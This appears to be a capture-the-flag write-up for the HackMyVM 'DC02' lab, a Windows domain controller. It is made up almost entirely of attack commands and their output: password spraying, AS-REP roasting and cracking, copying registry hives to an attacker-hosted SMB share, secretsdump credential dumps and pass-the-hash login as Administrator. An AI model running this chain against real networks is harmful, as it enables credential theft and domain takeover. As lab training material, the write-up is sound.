---
date: 2024-11-28T20:23:09+08:00
title : 'HackMyVM-DC02'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -sT -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49664,49667,49678,49708 192.168.24.149 -o nmapscan/nmap_tcp
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-11-29 03:32:53Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49678/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49708/tcp open  msrpc         Microsoft Windows RPC
MAC Address: 08:00:27:79:0A:E3 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|11|2016|10 (95%)
OS CPE: cpe:/o:microsoft:windows_server_2016 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Microsoft Windows Server 2022 (95%), Microsoft Windows 11 21H2 (91%), Microsoft Windows Server 2016 (91%), Microsoft Windows 10 (86%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2024-11-29T03:33:45
|_  start_date: N/A
|_clock-skew: 14h59m58s
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:79:0a:e3 (Oracle VirtualBox virtual NIC)

$ head -n 1000 /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt > user.dir

$ crackmapexec smb 192.168.24.149 -u user.dir -p user.dir --no-bruteforce
SMB         192.168.24.149  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.24.149  445    DC01             [+] SOUPEDECODE.LOCAL\charlie:charlie

$ crackmapexec smb 192.168.24.149 -d 'SOUPEDECODE.LOCAL' -u 'charlie' -p 'charlie' --shares
SMB         192.168.24.149  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.24.149  445    DC01             [+] SOUPEDECODE.LOCAL\charlie:charlie
SMB         192.168.24.149  445    DC01             [+] Enumerated shares
SMB         192.168.24.149  445    DC01             Share           Permissions     Remark
SMB         192.168.24.149  445    DC01             -----           -----------     ------
SMB         192.168.24.149  445    DC01             ADMIN$                          Remote Admin
SMB         192.168.24.149  445    DC01             C$                              Default share
SMB         192.168.24.149  445    DC01             IPC$            READ            Remote IPC
SMB         192.168.24.149  445    DC01             NETLOGON        READ            Logon server share
SMB         192.168.24.149  445    DC01             SYSVOL          READ            Logon server share

$ impacket-lookupsid 'SOUPEDECODE.LOCAL/charlie:charlie@192.168.24.149' > lookupsid.txt
$ cat lookupsid.txt| grep SidTypeUser| awk '{print $2}'| cut -d '\' -f2 | cut -d ' ' -f1 | tee domain_users.txt

$ impacket-GetNPUsers -usersfile domain_users.txt -dc-ip 192.168.24.149 'SOUPEDECODE.LOCAL/charlie:charlie'
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User DC01$ doesn't have UF_DONT_REQUIRE_PREAUTH set
...
[-] User caiden36 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User xbella37 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User smark38 doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$zximena448@SOUPEDECODE.LOCAL:dbe4ef6dd6cb7b9f937414dd5f5f984e$fbdd93ad9d9742e2c143c9f626b292df35ea6665d26e96c413cc5615379fa4ef334f84b992fd52c8b94c7c94e2e39973fd50faf0d400cee12842069d01d52e804f51f5ebfae95f5339fe37fb353bb74d5e14f6825b819ff7107bc6aeba5d640e486cde965d12d955731f50d91ac6e5a9b3d189b4279098813ed1b1b35d7367ecc7828ec3dcc62b2a38e80da19c89e1197d08399fcfaa587f72b8294f6f5268cd1c1f9397d2ac3fb701c00a8a81415fa6250bbe67a689aac451288786597093941bd7874fa3c169142ede10929e25c89619c831a5e33042278288c59af19933a75d94b7eb43cf248d5711793bbb319d8913450b6e88ad
...

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
internet         ($krb5asrep$23$zximena448@SOUPEDECODE.LOCAL)

$ crackmapexec smb 192.168.24.149 -d 'SOUPEDECODE.LOCAL' -u 'zximena448' -p 'internet' --shares
SMB         192.168.24.149  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.24.149  445    DC01             [+] SOUPEDECODE.LOCAL\zximena448:internet
SMB         192.168.24.149  445    DC01             [+] Enumerated shares
SMB         192.168.24.149  445    DC01             Share           Permissions     Remark
SMB         192.168.24.149  445    DC01             -----           -----------     ------
SMB         192.168.24.149  445    DC01             ADMIN$          READ            Remote Admin
SMB         192.168.24.149  445    DC01             C$              READ,WRITE      Default share
SMB         192.168.24.149  445    DC01             IPC$            READ            Remote IPC
SMB         192.168.24.149  445    DC01             NETLOGON        READ            Logon server share
SMB         192.168.24.149  445    DC01             SYSVOL          READ            Logon server share

$ smbclient -U 'zximena448' --password 'internet' //192.168.31.68/C$

smb: \Users\zximena448\Desktop\> get user.txt
getting file \Users\zximena448\Desktop\user.txt of size 33 as user.txt (0.6 KiloBytes/sec) (average 0.6 KiloBytes/sec)
$ cat user.txt
2fe79eb0e02ecd4dd2833cfcbbdb504c

$ mkdir smbshare
$ impacket-smbserver -smb2support 'smbshare' smbshare
$ impacket-reg 'SOUPEDECODE.LOCAL/zximena448:internet@192.168.31.68' backup -o //192.168.31.240/smbshare

$ impacket-secretsdump -sam SAM.save -security SECURITY.save -system SYSTEM.save LOCAL
[*] Target system bootKey: 0x0c7ad5e1334e081c4dfecd5d77cc2fc6
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:209c6174da490caeb422f3fa5a7ae634:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
$MACHINE.ACC:plain_password_hex:77be8d5ecb59e18b78367917394608c59215b83fb21fc54908646cf60914b3c92cfdccbdae841e5fd20714582f0561de6691c181237cf608dcb7a10f198026729ebf560b76d33f3ba6ec5af88f19fb58d13cd4697569f20d0e87a5b260a318ea0a3d8923a1d53b326653dd4d53bbdea5e6c704f4e4dd0c0e9337561cb0da731b56ff02caf3143fa36aa4c71fee9c22084e154060ebcdfe3a74dadf0250fe36df9592f842c5ec6a57f59d0c8cc06ef8276e36f58be77ef9674a3273340e172763be1023ef576da5458fa11dd1b18bb22a7e2fa368267721e2a7a593b920df55c911c617ec1a3714d2b61ae37fab3f6389
$MACHINE.ACC: aad3b435b51404eeaad3b435b51404ee:2172ca24b450772fcc9bd1bfdc7e175b
[*] DPAPI_SYSTEM
dpapi_machinekey:0x829d1c0e3b8fdffdc9c86535eac96158d8841cf4
dpapi_userkey:0x4813ee82e68a3bf9fec7813e867b42628ccd9503
[*] NL$KM
 0000   44 C5 ED CE F5 0E BF 0C  15 63 8B 8D 2F A3 06 8F   D........c../...
 0010   62 4D CA D9 55 20 44 41  75 55 3E 85 82 06 21 14   bM..U DAuU>...!.
 0020   8E FA A1 77 0A 9C 0D A4  9A 96 44 7C FC 89 63 91   ...w......D|..c.
 0030   69 02 53 95 1F ED 0E 77  B5 24 17 BE 6E 80 A9 91   i.S....w.$..n...
NL$KM:44c5edcef50ebf0c15638b8d2fa3068f624dcad95520444175553e85820621148efaa1770a9c0da49a96447cfc896391690253951fed0e77b52417be6e80a991
[*] Cleaning up...

$ crackmapexec smb 192.168.31.68 -u domain_users.txt -H '2172ca24b450772fcc9bd1bfdc7e175b'
SMB         192.168.31.68   445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.68   445    DC01             [-] SOUPEDECODE.LOCAL\Administrator:2172ca24b450772fcc9bd1bfdc7e175b STATUS_LOGON_FAILURE
SMB         192.168.31.68   445    DC01             [-] SOUPEDECODE.LOCAL\Guest:2172ca24b450772fcc9bd1bfdc7e175b STATUS_LOGON_FAILURE
SMB         192.168.31.68   445    DC01             [-] SOUPEDECODE.LOCAL\krbtgt:2172ca24b450772fcc9bd1bfdc7e175b STATUS_LOGON_FAILURE
SMB         192.168.31.68   445    DC01             [+] SOUPEDECODE.LOCAL\DC01$:2172ca24b450772fcc9bd1bfdc7e175b

$ impacket-secretsdump 'SOUPEDECODE.LOCAL/DC01$@192.168.31.68' -hashes 'aad3b435b51404eeaad3b435b51404ee:2172ca24b450772fcc9bd1bfdc7e175b'
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8982babd4da89d33210779a6c5b078bd:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:fb9d84e61e78c26063aced3bf9398ef0:::
soupedecode.local\bmark0:1103:aad3b435b51404eeaad3b435b51404ee:d72c66e955a6dc0fe5e76d205a630b15:::
soupedecode.local\otara1:1104:aad3b435b51404eeaad3b435b51404ee:ee98f16e3d56881411fbd2a67a5494c6:::
soupedecode.local\kleo2:1105:aad3b435b51404eeaad3b435b51404ee:bda63615bc51724865a0cd0b4fd9ec14:::
soupedecode.local\eyara3:1106:aad3b435b51404eeaad3b435b51404ee:68e34c259878fd6a31c85cbea32ac671:::
soupedecode.local\pquinn4:1107:aad3b435b51404eeaad3b435b51404ee:92cdedd79a2fe7cbc8c55826b0ff2d54:::
soupedecode.local\jharper5:1108:aad3b435b51404eeaad3b435b51404ee:800f9c9d3e4654d9bd590fc4296adf01:::
soupedecode.local\bxenia6:1109:aad3b435b51404eeaad3b435b51404ee:d997d3309bc876f12cbbe932d82b18a3:::
soupedecode.local\gmona7:1110:aad3b435b51404eeaad3b435b51404ee:c2506dfa7572da51f9f25b603da874d4:::
soupedecode.local\oaaron8:1111:aad3b435b51404eeaad3b435b51404ee:869e9033466cb9f7f8d0ce5a5c3305c6:::
soupedecode.local\pleo9:1112:aad3b435b51404eeaad3b435b51404ee:54a3a0c87893e1051e6f7b629ca144ef:::
soupedecode.local\evictor10:1113:aad3b435b51404eeaad3b435b51404ee:c918a6413865d3701a40071365fa1c3e:::
soupedecode.local\wreed11:1114:aad3b435b51404eeaad3b435b51404ee:a581adbf0e50ba5e4b4c4d95ca190471:::
soupedecode.local\bgavin12:1115:aad3b435b51404eeaad3b435b51404ee:ba78418ef53add0841b76f103e487bf5:::
...

$ evil-winrm -i 192.168.31.68 -u Administrator -H '8982babd4da89d33210779a6c5b078bd'
*Evil-WinRM* PS C:\Users\Administrator\Desktop> whoami
soupedecode\administrator
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
d41d8cd98f00b204e9800998ecf8427e
```
